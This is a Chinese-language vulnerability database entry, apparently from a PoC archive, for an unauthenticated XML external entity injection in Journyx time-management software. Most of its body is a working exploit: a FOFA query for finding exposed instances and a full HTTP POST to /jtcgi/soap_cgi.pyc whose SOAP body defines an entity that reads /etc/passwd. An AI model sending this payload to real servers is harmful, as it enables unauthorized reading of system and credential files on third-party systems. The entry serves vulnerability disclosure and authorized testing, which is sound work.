---
title: Journyx存在未经身份验证的XML外部实体注入
cve: ''
severity: 高危
type: XML注入
vendor: journyx
product: Journyx
published: '2024-08-08'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-7862.html
biupoc_url: https://poc.biu.life/ti/U9l2PUMZduHTcAflcASLoTXtIkqdvlhrSC_GFfbx6A8B771rpF-dXxIHkpK-MNrLYW-PF6M4YEXP9eUezT5-G3rAnsDhvsQfcKRthwpZYh6e7A
references: []
---

# Journyx存在未经身份验证的XML外部实体注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/U9l2PUMZduHTcAflcASLoTXtIkqdvlhrSC_GFfbx6A8B771rpF-dXxIHkpK-MNrLYW-PF6M4YEXP9eUezT5-G3rAnsDhvsQfcKRthwpZYh6e7A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：XML注入
- **影响产品**：Journyx
- **收录日期**：2024-08-08
- **PoC 状态**：Public

## 描述

Journyx是一个企业时间管理软件品牌，它提供了一系列的时间管理和费用报销解决方案，旨在帮助企业更好地跟踪和管理员工的工作时间、项目成本以及可报销费用。Journyx存在未经身份验证的XML外部实体注入,未授权的攻击者可利用此漏洞读取系统内部配置文件，造成信息泄露。

## PoC

```http
# Journyx存在未经身份验证的XML外部实体注入



Journyx项目管理软件 soap_cgi.pyc 接口存在XML实体注入漏洞，未经身份认证的攻击者可以利用此漏洞读取系统内部敏感文件，获取敏感信息，使系统处于极不安全的状态。



## fofa



```javascript

"Journyx"

```



## poc



```javascript

POST /jtcgi/soap_cgi.pyc HTTP/1.1

Host: 

Accept: */*

Content-Type: application/x-www-form-urlencoded

Accept-Ldwk: bG91ZG9uZ3dlbmt1

User-Agent: curl/8.1.2

Content-Length: 333



<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM "file:///etc/passwd">]><soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/"><soapenv:Header/><soapenv:Body><changeUserPassword><username>&test;</username><curpwd>zzz</curpwd><newpwd>zzz123</newpwd></changeUserPassword></soapenv:Body></soapenv:Envelope>

```



![img](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202408091049662.png)
```

独立文件：[`pocs/2024/2024_journyx存在未经身份验证的xml外部实体注入.http`](../../pocs/2024/2024_journyx存在未经身份验证的xml外部实体注入.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2024-7862.html
- 无
